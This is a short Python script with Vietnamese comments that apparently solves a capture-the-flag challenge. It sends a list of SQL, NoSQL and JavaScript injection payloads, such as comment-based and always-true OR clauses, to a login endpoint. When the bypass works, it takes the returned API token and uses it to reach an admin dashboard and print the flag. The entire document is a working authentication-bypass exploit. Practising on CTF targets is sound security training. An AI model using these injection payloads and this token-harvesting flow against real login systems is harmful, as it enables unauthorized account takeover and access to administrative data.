import requests

seed = "your_seed_here"
url = f"https://hackforachangeruntime.vercel.app/api/welfarenet-admin?seed={seed}&action=login"

# Danh sách các payload để đánh lừa truy vấn (SQL, JS, NoSQL)
payloads = [
    # 1. Bypass bằng SQL Comment (Bỏ qua check password)
    {"username": "admin' --", "password": "a"},
    {"username": "admin\" --", "password": "a"},
    
    # 2. Bypass bằng phép OR ép logic luôn đúng cho user admin (SQL)
    {"username": "admin", "password": "' OR username='admin"},
    {"username": "admin", "password": "' OR '1'='1"},
    
    # 3. Bypass bằng phép OR (Javascript / NoSQL custom engine)
    {"username": "admin", "password": "\" || username==\"admin"},
    {"username": "admin", "password": "\" || \"1\"==\"1"},
    
    # 4. JS Comment
    {"username": "admin\" //", "password": "a"}
]

print("[*] Đang tiến hành thử Auth Bypass...")
for p in payloads:
    print(f"[*] Thử payload: {p}")
    response = requests.post(url, json=p)
    
    if "api_token" in response.text:
        print("\n[+] ĐĂNG NHẬP THÀNH CÔNG!")
        print("Response:", response.text)
        
        # Trích xuất api_token
        token = response.json().get('session', {}).get('api_token')
        print(f"\n[+] Đã lấy được API Token: {token}")
        
        # Bước 2: Dùng token để truy cập Admin Dashboard lấy Flag
        dashboard_url = f"https://hackforachangeruntime.vercel.app/api/welfarenet-admin?seed={seed}&action=dashboard&api_token={token}"
        print("\n[*] Đang truy cập Admin Dashboard để lấy Flag...")
        dash_res = requests.get(dashboard_url)
        print("[+] KẾT QUẢ DASHBOARD (CHỨA FLAG):")
        print(dash_res.text)
        break
    else:
        print("[-] Thất bại (Lỗi: {})".format(response.text.strip()))